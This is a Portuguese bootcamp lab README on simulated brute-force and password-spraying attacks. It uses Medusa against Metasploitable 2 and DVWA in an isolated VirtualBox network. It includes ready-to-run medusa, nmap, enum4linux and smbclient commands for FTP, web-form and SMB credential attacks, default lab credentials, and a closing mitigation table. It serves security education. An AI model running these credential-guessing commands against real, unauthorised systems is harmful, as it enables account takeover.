# Projeto Prático: Simulação de Ataques de Força Bruta com Kali Linux e Medusa

Documentação técnica elaborada como entrega de projeto prático do bootcamp **Santander Cibersegurança do Zero à Prática** (DIO), demonstrando cenários controlados de ataques de força bruta e *password spraying* com **Medusa** em ambiente isolado (**Metasploitable 2** e **DVWA**), além de medidas defensivas e de mitigação.

> **Aviso legal e ético:** Todo o conteúdo deste repositório tem finalidade estritamente educacional e deve ser reproduzido apenas em ambientes virtuais isolados ou sistemas com autorização explícita por escrito. O uso destas técnicas contra alvos não autorizados é crime.

---

## Objetivos

- Configurar um laboratório isolado com rede interna (*Host-Only*) no VirtualBox.
- Executar reconhecimento básico de serviços expostos com `nmap`.
- Simular ataques controlados com `medusa` em três cenários:
  1. Força bruta em serviço **FTP** (porta `21/TCP`);
  2. Automação de tentativas em formulário web no **DVWA** (porta `80/TCP`);
  3. Enumeração de usuários e *password spraying* em **SMB** (portas `139/445/TCP`).
- Validar os acessos obtidos e documentar medidas práticas de mitigação.

---

## Estrutura do Repositório

```text
brute-force-medusa-lab/
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
└── images/              # Opcional: capturas de tela da execução
```

---

## Topologia e Configuração do Ambiente

O laboratório utiliza o **VirtualBox** com adaptador de rede **Host-Only** (`vboxnet0` / faixa `192.168.56.0/24`), garantindo que o tráfego fique restrito entre as máquinas do laboratório, sem exposição à internet.

| Máquina | Função | Sistema | IP de exemplo (Host-Only) |
| :--- | :--- | :--- | :--- |
| Atacante | Reconhecimento e auditoria | Kali Linux | `192.168.56.102` |
| Alvo | Serviços vulneráveis (FTP, SMB, DVWA) | Metasploitable 2 | `192.168.56.101` |

> **Observação:** Os IPs acima são exemplos da faixa padrão do VirtualBox. Confirme os endereços atribuídos na sua máquina com `ip a` (ou `ifconfig`) e ajuste os comandos conforme necessário.

### Passo a passo no VirtualBox

1. Configure o adaptador de rede de cada VM como **Placa em modo exclusivo de hospedeiro (Host-Only Adapter)**.
2. Inicie o Metasploitable 2 (credenciais padrão do console: `msfadmin` / `msfadmin`) e anote o IP atribuído à interface de rede.
3. No Kali Linux, confirme a conectividade com o alvo:

```bash
ping -c 4 192.168.56.101
```

*(Alternativa para máquinas com menos RAM: utilizar o Kali Linux instalado nativamente em dual-boot ou limitar o Metasploitable 2 a 512 MB–1 GB de RAM.)*

---

## Reconhecimento Inicial (Nmap)

Antes dos testes de autenticação, mapeie as portas e versões dos serviços-alvo:

```bash
nmap -sV -p 21,80,139,445 192.168.56.101
```

Serviços esperados no Metasploitable 2:

- **21/TCP (FTP):** `vsftpd 2.3.4`
- **80/TCP (HTTP):** Apache com **DVWA** acessível em `http://192.168.56.101/dvwa/`
- **139/TCP e 445/TCP (SMB):** Samba

---

## Wordlists Utilizadas

Para agilizar os testes em laboratório controlado, foram criadas duas listas reduzidas em `wordlists/`:

- `wordlists/users.txt`: nomes comuns de contas locais e administrativas (`admin`, `root`, `user`, `msfadmin`, `postgres`, etc.).
- `wordlists/passwords.txt`: senhas fracas/padrão utilizadas no cenário (`123456`, `password`, `admin`, `msfadmin`, etc.).

---

## Cenários de Ataque Simulados

### 1. Força Bruta em FTP (`ftp`)

Teste de dicionário contra um usuário específico (`msfadmin`), parando na primeira credencial válida (`-f`) e utilizando 4 threads (`-t 4`):

```bash
medusa -h 192.168.56.101 -u msfadmin -P wordlists/passwords.txt -M ftp -t 4 -f
```

Para testar múltiplas combinações de usuários e senhas simultaneamente:

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

**Validação de acesso:**

```bash
ftp 192.168.56.101
```

Utilize as credenciais encontradas (`msfadmin` / `msfadmin` no ambiente padrão) e verifique se o shell FTP libera listagem com `ls`.

---

### 2. Automação em Formulário Web — DVWA (`web-form`)

O módulo `web-form` do Medusa permite automatizar requisições contra formulários de login HTTP com base em uma string de falha (`DENY-SIGNAL`).

Antes de executar, valide a sintaxe exata suportada pela sua versão do Medusa:

```bash
medusa -M web-form -q
```

Exemplo de execução direcionada à tela de login do DVWA (`http://192.168.56.101/dvwa/login.php`):

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login" \
  -t 4 -f
```

**Observações técnicas do cenário web:**

- No DVWA padrão do Metasploitable 2, as credenciais administrativas de exemplo são `admin` / `password`.
- Versões mais recentes do DVWA adicionam token anti-CSRF (`user_token`) no formulário de login e usam requisições `GET` autenticadas por cookie (`PHPSESSID` e `security=low`) no módulo interno `/dvwa/vulnerabilities/brute/`. Nesses casos, é necessário ajustar o método/cabeçalhos ou utilizar alternativas como `hydra`, **Burp Suite** ou script em Python que capture o token CSRF a cada requisição.

**Validação de acesso:** acesse `http://192.168.56.101/dvwa/` no navegador e autentique-se com as credenciais identificadas.

---

### 3. Enumeração e Password Spraying em SMB (`smbnt`)

No *password spraying*, em vez de disparar milhares de senhas contra um único usuário (o que costuma acionar bloqueio de conta), testa-se **uma única senha comum contra vários usuários**.

**Etapa A — Enumeração de usuários e compartilhamentos:**

```bash
enum4linux -U 192.168.56.101
smbclient -L //192.168.56.101 -N
```

Use os usuários identificados para atualizar `wordlists/users.txt`.

**Etapa B — Password spraying com Medusa:**

Verifique as opções do módulo na sua versão (`medusa -M smbnt -q`) e execute o spraying com senha única (`-p`):

```bash
medusa -h 192.168.56.101 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 4
```

**Validação de acesso:**

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## Principais Parâmetros do Medusa

| Flag | Descrição |
| :--- | :--- |
| `-h` | IP ou hostname único do alvo |
| `-U` / `-u` | Arquivo de usuários (`-U`) ou usuário único (`-u`) |
| `-P` / `-p` | Arquivo de senhas (`-P`) ou senha única (`-p`) |
| `-M` | Módulo do serviço (`ftp`, `web-form`, `smbnt`, etc.) |
| `-m` | Parâmetro específico do módulo |
| `-t` | Quantidade de threads simultâneas por host |
| `-f` | Interrompe o teste no host após encontrar a primeira credencial válida |

---

## Vulnerabilidades Observadas e Recomendações de Mitigação

| Serviço | Risco Principal | Medidas de Mitigação |
| :--- | :--- | :--- |
| **FTP** | Credenciais trafegam em texto claro e ausência de limite de tentativas facilita força bruta | Desativar FTP e migrar para **SFTP** ou **FTPS**; remover contas padrão; aplicar **Fail2ban** e restrição de IP por firewall |
| **Web (DVWA)** | Ausência de *rate limiting*, *lockout*, MFA e proteção CSRF em formulários de login | Implementar **bloqueio progressivo / rate limiting**, CAPTCHA após falhas, tokens **anti-CSRF**, **MFA** e senhas fortes |
| **SMB** | Enumeração anônima de usuários/compartilhamentos e uso de senhas fracas compartilhadas | Restringir enumeração anônima (*null sessions*), desativar **SMBv1**, exigir assinatura SMB, aplicar política de senhas complexas e segmentar portas `139/445` fora da internet |
| **Geral** | Falta de visibilidade sobre tentativas massivas de login | Centralizar logs em **SIEM**, gerar alertas para picos de falha de autenticação (`4625` no Windows, `/var/log/auth.log` ou equivalente no Linux) e aplicar menor privilégio |

---

## Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/docs/)
- [Medusa — Repositório e Documentação](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/docs.html)
- [OWASP — Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
